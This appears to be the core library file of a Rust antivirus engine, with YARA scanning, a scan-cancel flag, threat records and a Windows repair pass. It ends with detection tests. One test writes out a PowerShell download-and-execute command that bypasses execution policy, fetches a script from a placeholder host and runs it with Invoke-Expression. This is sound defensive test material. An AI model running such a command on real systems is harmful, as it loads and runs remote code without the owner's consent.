pub mod advanced_detectors;
pub mod ai_engine;
pub mod exclusions;
pub mod hardening;
pub mod network_shield;
pub mod process_guard;
pub mod quarantine;
pub mod ransomware;
pub mod realtime;
pub mod scanner;
pub mod self_defense;
pub mod usb_guard;
pub mod windows_repair;

use boreal::Scanner as YaraScanner;
use scanner::{compile_yara_scanner, EcoConfig, ScanMode, ScanProgress, ScanSummary, ThreatFinding};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex, RwLock};
use threat_db::ThreatDatabase;

pub const APP_VERSION: &str = env!("CARGO_PKG_VERSION");

/// Central thread-safe Antivirus Engine state shared by the CLI and Tauri v2 backend.
pub struct AntivirusEngine {
    pub db: Arc<RwLock<ThreatDatabase>>,
    pub yara: Arc<RwLock<Arc<YaraScanner>>>,
    pub yara_loaded_files: Arc<RwLock<usize>>,
    pub eco: Arc<RwLock<EcoConfig>>,
    pub exclusions: Arc<RwLock<exclusions::ExclusionsConfig>>,
    pub self_defense: Arc<self_defense::SelfDefenseGuard>,
    pub realtime: Arc<Mutex<realtime::RealtimeShield>>,
    pub ransomware: Arc<Mutex<ransomware::RansomwareShield>>,
    pub usb_guard: Arc<Mutex<usb_guard::UsbAutoGuard>>,
    pub repair_config: Arc<RwLock<windows_repair::AutoRepairConfig>>,
    pub repair_in_progress: Arc<AtomicBool>,
    pub last_repair_report: Arc<RwLock<Option<windows_repair::WindowsHealthReport>>>,
    pub total_repairs: Arc<AtomicUsize>,
    pub last_deep_repair_utc: Arc<Mutex<Option<i64>>>,
    pub recent_threats: Arc<RwLock<Vec<ThreatFinding>>>,
    pub active_scan_cancel: Arc<Mutex<Option<Arc<AtomicBool>>>>,
}

impl Default for AntivirusEngine {
    fn default() -> Self {
        Self::new()
    }
}

impl AntivirusEngine {
    pub fn new() -> Self {
        let db = ThreatDatabase::load_or_init();
        let compiled = compile_yara_scanner();
        Self {
            db: Arc::new(RwLock::new(db)),
            yara: Arc::new(RwLock::new(Arc::new(compiled.scanner))),
            yara_loaded_files: Arc::new(RwLock::new(compiled.loaded_rule_files)),
            eco: Arc::new(RwLock::new(EcoConfig::default())),
            exclusions: Arc::new(RwLock::new(exclusions::ExclusionsConfig::load())),
            self_defense: Arc::new(self_defense::SelfDefenseGuard::new()),
            realtime: Arc::new(Mutex::new(realtime::RealtimeShield::new())),
            ransomware: Arc::new(Mutex::new(ransomware::RansomwareShield::new())),
            usb_guard: Arc::new(Mutex::new(usb_guard::UsbAutoGuard::new())),
            repair_config: Arc::new(RwLock::new(windows_repair::AutoRepairConfig::load())),
            repair_in_progress: Arc::new(AtomicBool::new(false)),
            last_repair_report: Arc::new(RwLock::new(None)),
            total_repairs: Arc::new(AtomicUsize::new(0)),
            last_deep_repair_utc: Arc::new(Mutex::new(None)),
            recent_threats: Arc::new(RwLock::new(Vec::new())),
            active_scan_cancel: Arc::new(Mutex::new(None)),
        }
    }

    pub fn windows_repair_status(&self) -> windows_repair::WindowsRepairStatus {
        windows_repair::WindowsRepairStatus {
            config: self
                .repair_config
                .read()
                .map(|c| c.clone())
                .unwrap_or_default(),
            repair_in_progress: self.repair_in_progress.load(Ordering::Relaxed),
            last_report: self
                .last_repair_report
                .read()
                .ok()
                .and_then(|r| r.clone()),
            total_repairs_performed: self.total_repairs.load(Ordering::Relaxed),
        }
    }

    /// Execute a lossless Windows audit/repair pass with concurrency guard & deep-scan cooldown.
    pub fn run_windows_repair_pass(
        &self,
        auto_fix: bool,
        requested_deep_mode: windows_repair::DeepRepairMode,
    ) -> windows_repair::WindowsHealthReport {
        if self
            .repair_in_progress
            .compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst)
            .is_err()
        {
            if let Ok(guard) = self.last_repair_report.read() {
                if let Some(existing) = guard.as_ref() {
                    return existing.clone();
                }
            }
            return windows_repair::audit_and_repair_windows(
                false,
                windows_repair::DeepRepairMode::None,
                false,
            );
        }

        let cfg = self
            .repair_config
            .read()
            .map(|c| c.clone())
            .unwrap_or_default();

        let effective_deep_mode = match requested_deep_mode {
            windows_repair::DeepRepairMode::CheckAndRepairIfCorrupt => {
                let now = chrono::Utc::now().timestamp();
                let mut allow = true;
                if let Ok(mut last_guard) = self.last_deep_repair_utc.lock() {
                    if let Some(prev) = *last_guard {
                        if now - prev < 6 * 3600 {
                            allow = false;
                        }
                    }
                    if allow {
                        *last_guard = Some(now);
                    }
                }
                if allow {
                    windows_repair::DeepRepairMode::CheckAndRepairIfCorrupt
                } else {
                    windows_repair::DeepRepairMode::None
                }
            }
            other => other,
        };

        let report = windows_repair::audit_and_repair_windows(
            auto_fix,
            effective_deep_mode,
            cfg.auto_restart_explorer,
        );
        if report.issues_repaired > 0 {
            self.total_repairs
                .fetch_add(report.issues_repaired, Ordering::Relaxed);
        }
        if let Ok(mut guard) = self.last_repair_report.write() {
            *guard = Some(report.clone());
        }
        self.repair_in_progress.store(false, Ordering::SeqCst);
        report
    }

    pub fn reload_yara(&self) -> usize {
        let compiled = compile_yara_scanner();
        let count = compiled.loaded_rule_files;
        if let Ok(mut y) = self.yara.write() {
            *y = Arc::new(compiled.scanner);
        }
        if let Ok(mut c) = self.yara_loaded_files.write() {
            *c = count;
        }
        count
    }

    pub fn record_threat(&self, finding: ThreatFinding) {
        if let Ok(mut list) = self.recent_threats.write() {
            list.insert(0, finding);
            if list.len() > 200 {
                list.truncate(200);
            }
        }
    }

    pub fn dismiss_threat(&self, file_path: &str) {
        if let Ok(mut list) = self.recent_threats.write() {
            list.retain(|t| t.file_path != file_path);
        }
    }

    pub fn run_scan<F>(
        &self,
        mode: ScanMode,
        custom_paths: Vec<PathBuf>,
        auto_quarantine: bool,
        on_progress: F,
    ) -> anyhow::Result<ScanSummary>
    where
        F: FnMut(ScanProgress) + Send,
    {
        let targets = match mode {
            ScanMode::Quick => scanner::quick_scan_paths(),
            ScanMode::Full => scanner::full_scan_paths(),
            ScanMode::Custom | ScanMode::SingleFile => custom_paths,
        };

        let cancel = Arc::new(AtomicBool::new(false));
        if let Ok(mut guard) = self.active_scan_cancel.lock() {
            *guard = Some(Arc::clone(&cancel));
        }

        let db = self.db.read().map_err(|_| anyhow::anyhow!("DB lock poisoned"))?.clone();
        let yara = self
            .yara
            .read()
            .map_err(|_| anyhow::anyhow!("YARA lock poisoned"))?
            .clone();
        let eco = self.eco.read().map_err(|_| anyhow::anyhow!("Eco lock poisoned"))?.clone();

        let summary = scanner::run_scan(
            mode,
            targets,
            &db,
            &yara,
            &eco,
            auto_quarantine,
            cancel,
            on_progress,
        )?;

        for t in &summary.threats {
            self.record_threat(t.clone());
        }

        if let Ok(mut guard) = self.active_scan_cancel.lock() {
            *guard = None;
        }

        Ok(summary)
    }

    pub fn cancel_active_scan(&self) {
        if let Ok(guard) = self.active_scan_cancel.lock() {
            if let Some(ref flag) = *guard {
                flag.store(true, std::sync::atomic::Ordering::Relaxed);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_eicar_detection_via_yara_and_hash() {
        let engine = AntivirusEngine::new();
        let mut eicar = Vec::with_capacity(68);
        eicar.extend_from_slice(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}");
        eicar.extend_from_slice(b"$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");

        let db = engine.db.read().unwrap();
        let yara = engine.yara.read().unwrap();
        let finding = scanner::scan_bytes(
            std::path::Path::new("eicar_memory_test.com"),
            &eicar,
            &db,
            &yara,
            false,
        )
        .expect("EICAR must be detected");
        assert_eq!(finding.verdict, ai_engine::ThreatVerdict::Malicious);
        assert!(
            finding.yara_matches.iter().any(|r| r == "EICAR_Standard_Test_File"),
            "expected YARA rule match, got {:?}",
            finding.yara_matches
        );
    }

    #[test]
    fn test_ondisk_script_scan_detects_threat() {
        let engine = AntivirusEngine::new();
        let tmp = std::env::temp_dir().join("uv_ondisk_script_test.ps1");
        let payload = b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA FromBase64String Net.WebClient DownloadString('http://example.invalid/x.ps1') Invoke-Expression";
        std::fs::write(&tmp, payload).unwrap();

        let db = engine.db.read().unwrap();
        let yara = engine.yara.read().unwrap();
        let finding = scanner::scan_single_file(&tmp, &db, &yara, 1024 * 1024, false)
            .expect("Suspicious PowerShell script on disk must be detected");
        assert_eq!(finding.verdict, ai_engine::ThreatVerdict::Malicious);
        let _ = std::fs::remove_file(&tmp);
    }
}
